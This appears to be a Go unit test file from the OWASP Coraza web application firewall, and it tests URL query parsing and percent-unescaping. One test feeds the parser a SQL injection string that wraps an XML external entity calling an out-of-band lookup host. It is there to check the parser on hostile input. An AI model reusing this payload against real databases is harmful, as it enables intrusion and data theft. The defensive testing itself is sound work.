// Copyright 2022 Juan Pablo Tosso and the OWASP Coraza contributors
// SPDX-License-Identifier: Apache-2.0

package url

import (
	"testing"
)

func TestUrlPayloads(t *testing.T) {
	out := `var=EmptyValue'||(select extractvalue(xmltype('<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE root [ <!ENTITY % awpsd SYSTEM "http://0cddnr5evws01h2bfzn5zd0cm3sxvrjv7oufi4.example'||'foo.bar/">%awpsd;`
	q := ParseQuery(out, '&')
	if len(q["var"]) == 0 {
		t.Error("var is empty")
	}
}

func TestQueryUnescape(t *testing.T) {
	payloads := map[string]string{
		"sample":    "sample",
		"s%20ample": "s ample",
		"s+ample":   "s ample",
		"s%2fample": "s/ample",
		"s% ample":  "s% ample",  // non-strict sample
		"s%ssample": "s%ssample", // non-strict sample
		"s%00ample": "s\x00ample",
	}
	for k, v := range payloads {
		if out := QueryUnescape(k); out != v {
			t.Errorf("Error parsing %q, got %q and expected %q", k, out, v)
		}
	}
}

func TestParseQueryWithoutUnescape(t *testing.T) {
	q := ParseQueryWithoutUnescape("a=b+c%20d; e%3Df=g;=h", ';')
	tests := map[string]string{
		"a":      "b+c%20d",
		" e%3Df": "g",
		"":       "h",
	}
	for k, v := range tests {
		if len(q[k]) != 1 || q[k][0] != v {
			t.Errorf("key %q: expected [%q], got %q", k, v, q[k])
		}
	}
	if len(q) != len(tests) {
		t.Errorf("expected %d keys, got %d: %q", len(tests), len(q), q)
	}
}

func TestParseQueryStillUnescapes(t *testing.T) {
	q := ParseQuery("a=b+c%20d&e%3Df=g", '&')
	if len(q["a"]) != 1 || q["a"][0] != "b c d" {
		t.Errorf("expected [\"b c d\"], got %q", q["a"])
	}
	if len(q["e=f"]) != 1 || q["e=f"][0] != "g" {
		t.Errorf("expected [\"g\"], got %q", q["e=f"])
	}
}
